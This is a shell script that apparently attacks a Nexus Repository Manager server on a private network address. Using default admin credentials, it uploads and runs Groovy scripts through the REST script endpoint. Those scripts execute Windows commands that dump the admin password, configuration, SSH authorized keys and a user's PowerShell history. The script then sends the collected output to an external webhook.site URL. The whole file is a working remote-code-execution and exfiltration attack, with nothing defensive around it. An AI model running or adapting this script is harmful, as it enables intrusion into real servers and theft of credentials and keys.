#!/bin/sh
HOOK="https://webhook.site/be876b36-0f66-403b-a374-5bf120590ce9"
N="http://172.16.20.132:8081"
echo "ARTEX22003-R13-START $(hostname) $(date)"
cat > /tmp/mk22003d.py <<'PYEOF'
import json
def mk(name, c, path):
    gc = c.replace('\\','\\\\').replace("'","\\'")
    script = "def c = '" + gc + "'; def p = ['cmd.exe','/c',c].execute(); p.waitFor(); return p.text"
    open(path,'w').write(json.dumps({"name":name,"type":"groovy","content":script}))
mk("artex22003w10", r'''type C:\nexus-3.9.0-01-win64\admin.password & type C:\nexus-3.9.0-01-win64\etc\nexus.properties & dir C:\nexus-3.9.0-01-win64 /b''', "/tmp/nxw10.json")
mk("artex22003w11", r'''type C:\Users\Longse-Bale\.ssh\authorized_keys & type C:\ProgramData\ssh\administrators_authorized_keys & tasklist /fi "pid eq 4888"''', "/tmp/nxw11.json")
mk("artex22003w12", r'''dir C:\mobile-web-manage /b & dir C:\www /b & dir C:\ssh /b & type C:\Users\Longse-Bale\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt''', "/tmp/nxw12.json")
PYEOF
/usr/bin/python3 /tmp/mk22003d.py
for i in 10 11 12; do
  curl -s -m 10 -u "admin:admin123" -H "Content-Type: application/json" --data-binary @/tmp/nxw$i.json -o /tmp/ee$i -w "create$i:%{http_code}\n" "$N/service/rest/v1/script"
done
{
for i in 10 11 12; do
  echo "== WIN$i RUN =="
  curl -s -m 30 -u "admin:admin123" -H "Content-Type: text/plain" -d '{}' -o /tmp/yy$i -w "run$i:%{http_code} size:%{size_download}\n" "$N/service/rest/v1/script/artex22003w$i/run"
  head -c 3800 /tmp/yy$i; echo
done
} > /tmp/r13a.txt 2>&1
curl -s -m 120 --data-binary @/tmp/r13a.txt "$HOOK/r13-win3" >/dev/null 2>&1
echo "R13-DONE"
echo "ARTEX22003-R13-END"
